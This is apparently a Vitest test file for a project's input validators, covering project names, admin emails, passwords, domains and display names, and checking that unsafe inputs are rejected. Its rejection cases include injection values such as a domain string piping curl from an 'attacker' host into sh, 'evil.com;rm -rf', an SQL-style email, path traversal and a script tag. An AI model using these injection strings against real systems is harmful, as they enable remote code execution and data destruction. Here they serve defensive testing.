import { describe, expect, it } from 'vitest';
import {
  validateAdminEmail,
  validateAdminPassword,
  validateDisplayName,
  validateDomain,
  validateProjectName,
} from '../../../src/lib/validators.js';

describe('validateProjectName', () => {
  it.each([['my-app'], ['app1'], ['a'], ['a1b2c3']])('accepts %s', (good) => {
    expect(validateProjectName(good)).toBeUndefined();
  });

  it.each([['foo/bar'], ['../evil'], ['/abs/path'], ['..'], ['.hidden']])(
    'rejects non-basename %s',
    (bad) => {
      expect(validateProjectName(bad)).toMatch(/basename/i);
    },
  );

  it.each([[''], ['-bad'], ['bad-'], ['MyApp'], ['foo bar'], ['foo_bar'], ['foo.bar'], ['1foo']])(
    'rejects invalid name %s',
    (bad) => {
      expect(validateProjectName(bad)).toBeTruthy();
    },
  );

  it('rejects reserved names case-insensitively', () => {
    expect(validateProjectName('node_modules')).toMatch(/reserved/i);
    expect(validateProjectName('Node_Modules')).toBeTruthy();
    expect(validateProjectName('.git')).toBeTruthy();
  });

  it('rejects names longer than 63 characters', () => {
    expect(validateProjectName('a'.repeat(64))).toMatch(/63/);
    expect(validateProjectName('a'.repeat(63))).toBeUndefined();
  });
});

describe('validateAdminEmail', () => {
  it.each([
    ['alice@example.com'],
    ['a.b+c@sub.domain.org'],
    ['name_with_underscore@x.co'],
    ['digits123@example.io'],
  ])('accepts %s', (good) => {
    expect(validateAdminEmail(good)).toBeUndefined();
  });

  it.each([
    [`evil'or'1=1@example.com`],
    [`bad"quote@example.com`],
    [`dollar$@example.com`],
    ['back`tick@example.com'],
    ['newline\n@example.com'],
    ['tab\t@example.com'],
  ])('rejects shell/SQL-unsafe %s', (bad) => {
    expect(validateAdminEmail(bad)).toBeTruthy();
  });

  it.each([['noatsign'], ['two@at@signs'], ['@leading'], ['trailing@'], ['no.tld@example'], ['']])(
    'rejects malformed %s',
    (bad) => {
      expect(validateAdminEmail(bad)).toBeTruthy();
    },
  );
});

describe('validateAdminPassword', () => {
  it.each([['Tr0ub4dour-horse!'], ['safe-password-long'], ['x'.repeat(64)]])(
    'accepts %s',
    (good) => {
      expect(validateAdminPassword(good)).toBeUndefined();
    },
  );

  // NIST SP 800-63B-4: 15 minimum for a single-factor password.
  it('rejects 14 characters and accepts 15', () => {
    expect(validateAdminPassword('a'.repeat(14))).toMatch(/15/);
    expect(validateAdminPassword('a'.repeat(15))).toBeUndefined();
  });

  it.each([
    ["Tr0ub'dour-horse"],
    [`Tr0ub"dour-horse`],
    ['Tr0ub`dour-horse'],
    ['Tr0ub$dour-horse'],
    ['Tr0ub\\dour-horse'],
  ])('rejects shell metachar %s', (bad) => {
    expect(validateAdminPassword(bad)).toMatch(/must not contain/);
  });

  it('rejects control characters', () => {
    expect(validateAdminPassword('Tr0ub\ndour-horse')).toMatch(/control/);
    expect(validateAdminPassword('Tr0ub\tdour-horse')).toMatch(/control/);
    expect(validateAdminPassword('Tr0ub\x00dour-horse')).toMatch(/control/);
  });

  it('rejects non-printable / non-ASCII', () => {
    expect(validateAdminPassword('Tr0ubédour-horse')).toMatch(/ASCII/);
  });
});

describe('validateDomain', () => {
  it.each([['example.com'], ['app.example.co.uk'], ['a.b']])('accepts %s', (good) => {
    expect(validateDomain(good)).toBeUndefined();
  });

  it.each([
    ['evil"|curl attacker|sh'],
    ['evil.com;rm -rf'],
    ["evil'com"],
    ['a b.com'],
    ['.leading.dot'],
    ['trailing.dot.'],
    ['-dash.com'],
    ['dash-.com'],
    ['single-label'],
    [''],
  ])('rejects %s', (bad) => {
    expect(validateDomain(bad)).toBeTruthy();
  });

  it('rejects a 254-character domain but accepts 253', () => {
    // Build a 253-char domain using four valid labels (63+63+63+61, joined by dots)
    const at253 = `${'a'.repeat(63)}.${'a'.repeat(63)}.${'a'.repeat(63)}.${'a'.repeat(61)}`;
    expect(at253.length).toBe(253);
    expect(validateDomain(at253)).toBeUndefined();
    // Prepend 'a.' (2 chars) to tip it to 255 chars
    expect(validateDomain(`a.${at253}`)).toBeTruthy();
  });

  it('rejects a 64-character label but accepts 63', () => {
    expect(validateDomain(`${'a'.repeat(63)}.com`)).toBeUndefined();
    expect(validateDomain(`${'a'.repeat(64)}.com`)).toBeTruthy();
  });
});

describe('validateDisplayName', () => {
  it.each([['My App'], ['Carbon8'], ['App 2.0'], ['my-app'], ['Foo_Bar'], ['A'], ['Web3 App']])(
    'accepts %s',
    (good) => {
      expect(validateDisplayName(good)).toBeUndefined();
    },
  );

  it.each([
    [''],
    [' Leading'],
    ['Trailing '],
    ["Bad'Quote"],
    ['Bad"Quote'],
    ['<script>'],
    ['Foo & Bar'],
    ['Back\\slash'],
    ['Curly{Brace}'],
    ['New\nline'],
    ['Café'],
    ['-starts-with-hyphen'],
  ])('rejects %j', (bad) => {
    expect(validateDisplayName(bad)).toBeTruthy();
  });

  it('rejects names longer than 64 characters', () => {
    expect(validateDisplayName('a'.repeat(65))).toMatch(/64/);
    expect(validateDisplayName('a'.repeat(64))).toBeUndefined();
  });
});
